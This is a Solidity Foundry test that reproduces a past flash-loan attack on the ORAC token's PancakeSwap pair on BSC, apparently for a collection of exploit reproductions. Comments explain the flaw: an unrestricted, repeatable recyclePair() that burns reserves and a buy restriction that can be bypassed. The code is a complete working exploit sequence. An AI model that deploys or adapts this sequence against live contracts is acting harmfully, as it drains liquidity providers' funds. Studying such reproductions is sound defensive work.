// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~2.27K USD (the ORAC/USDT pair lost 2,270.35 USDT of its 6,612.24 USDT; all of it went to the attacker)
// Attacker : https://bscscan.com/address/0x69f552f809ead4a8cb80fa3e397bee21a55a9879
// Attack Contract : https://bscscan.com/address/0xe35d7a8b5167d4240fb0fc8e0df772a58e328183 (created in the attack tx)
// Vulnerable Contract : https://bscscan.com/address/0xa204f98e95009537cfa1d70e70c1214d83ba0ca9
// Attack Tx : https://bscscan.com/tx/0xd67ac84893387cf226f83ab13b3c48879389e06ec0f4773e713f576f2f9f186d

// @Info
// Vulnerable Contract Code : https://bscscan.com/address/0xa204f98e95009537cfa1d70e70c1214d83ba0ca9#code (ORAC token)
// ORAC Staking : https://bscscan.com/address/0x68e00541aeec7ee110e15b0cbe2f4fcfa8b720f3#code
// Victim : https://bscscan.com/address/0xb9fc1f801d27e6c75930a6246a58a6f643cdd06b (ORAC/USDT PancakeSwap pair: its LP holders)

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133221557904560403
//
// ORAC.recyclePair() (verified, no access control) moves 0.25% of the pair's ORAC to the dead address and calls
// pair.sync(), once per day:
//     if (block.timestamp >= lastTime + 86400) { lastTime += 86400; super._transfer(pair, deadAddress, balanceOf(pair)/400); pair.sync(); }
// lastTime advances by one day per call, not to the current time. Nobody had called it for 192 days, so it could be
// called 192 times in one transaction, removing 1 - 0.9975^192 = 38% of whatever ORAC the pair holds at that moment
// and raising the ORAC price by the same step each call.
// ORAC blocks buys from the pair ('can not buy') unless the receiver is the Staking contract. Staking.buyORAC(usdt, min)
// forwards the contract's whole ORAC balance to the caller, and with usdt = 0 it passes the per-user limit check, so
// anyone can buy with the Staking contract as receiver and then collect the ORAC through buyORAC(0, 0).
// The attacker buys almost all of the pair's ORAC, calls recyclePair() 192 times on the little that is left, and sells
// the ORAC back into a pair whose ORAC reserve was cut by 38% while its USDT reserve was not.
// This is reserve manipulation: the pair pays out USDT by its reserves, and recyclePair() lowers the ORAC reserve
// without taking USDT out.
// The USDT comes from the same flash loan the attack used: all the USDT Lista Moolah holds (614,429.04 USDT, no fee),
// 92.9x the pair's USDT reserve. The number of recyclePair() calls follows from lastTime.
// testExploit: the full sequence.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IORAC is IERC20 {
    function lastTime() external view returns (uint256);
    function recyclePair() external;
}

interface IStaking {
    function buyORAC(uint256 usdtAmount, uint256 minTokenAmount) external;
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IPair {
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract ORAC_exp is BaseTestWithBalanceLog {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IORAC constant ORAC = IORAC(0xa204f98E95009537Cfa1D70e70c1214d83Ba0ca9);
    IPair constant PAIR = IPair(0xb9fC1f801d27e6C75930A6246a58A6f643CdD06B); // token0 = USDT, token1 = ORAC
    IStaking constant STAKING = IStaking(0x68E00541aeEC7ee110E15b0cBe2f4fcFA8B720f3);
    IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);

    uint256 usdtIn;
    uint256 pairUsdtBefore;

    function setUp() public {
        vm.createSelectFork("bsc", 137_113_684 - 1);
        fundingToken = address(USDT);
        vm.label(address(USDT), "USDT");
        vm.label(address(ORAC), "ORAC");
        vm.label(address(PAIR), "ORAC/USDT pair");
        vm.label(address(STAKING), "ORAC Staking");
        vm.label(address(ROUTER), "PancakeRouter");
        vm.label(address(MOOLAH), "Lista Moolah");
        (uint256 r0,,) = PAIR.getReserves();
        pairUsdtBefore = r0;
        usdtIn = USDT.balanceOf(address(MOOLAH)) - 1e6; // 1e6 wei of dust is kept for the zero-USDT buyORAC swap
        USDT.approve(address(ROUTER), type(uint256).max);
        USDT.approve(address(MOOLAH), type(uint256).max); // Moolah pulls the loan back after the callback
        ORAC.approve(address(ROUTER), type(uint256).max);
    }

    function testExploit() public balanceLog {
        uint256 before = USDT.balanceOf(address(this));
        MOOLAH.flashLoan(address(USDT), usdtIn + 1e6, "");
        int256 net = int256(USDT.balanceOf(address(this))) - int256(before);
        emit log_named_decimal_int("attacker net USDT", net, 18);
        assertGt(net, 0);
    }

    function onMoolahFlashLoan(uint256, bytes calldata) external {
        require(msg.sender == address(MOOLAH));
        // 1. Buy ORAC with the Staking contract as receiver (the only receiver ORAC lets the pair send to).
        swap(address(USDT), address(ORAC), usdtIn, address(STAKING));

        // 2. buyORAC(0, 0) swaps nothing and sends the Staking contract's whole ORAC balance to the caller.
        //    The dust makes its zero-USDT swap have a non-zero input.
        USDT.transfer(address(PAIR), 1e6);
        STAKING.buyORAC(0, 0);
        emit log_named_decimal_uint("ORAC collected through buyORAC(0,0)", ORAC.balanceOf(address(this)), 18);

        // 3. One recyclePair() per missed day: each burns 0.25% of the pair's ORAC and syncs.
        (, uint256 oracBefore,) = PAIR.getReserves();
        uint256 calls = (block.timestamp - ORAC.lastTime()) / 86400;
        for (uint256 i = 0; i < calls; i++) {
            ORAC.recyclePair();
        }
        (, uint256 oracAfter,) = PAIR.getReserves();
        emit log_named_uint("recyclePair calls", calls);
        emit log_named_decimal_uint("pair ORAC reserve before the calls", oracBefore, 18);
        emit log_named_decimal_uint("pair ORAC reserve after the calls", oracAfter, 18);

        // 4. Sell the ORAC back (5% goes to the project address).
        swap(address(ORAC), address(USDT), ORAC.balanceOf(address(this)), address(this));
        (uint256 r0,,) = PAIR.getReserves();
        emit log_named_decimal_uint("pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("pair USDT after", r0, 18);
    }

    function swap(address from, address to, uint256 amount, address receiver) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (from, to);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, receiver, block.timestamp);
    }
}
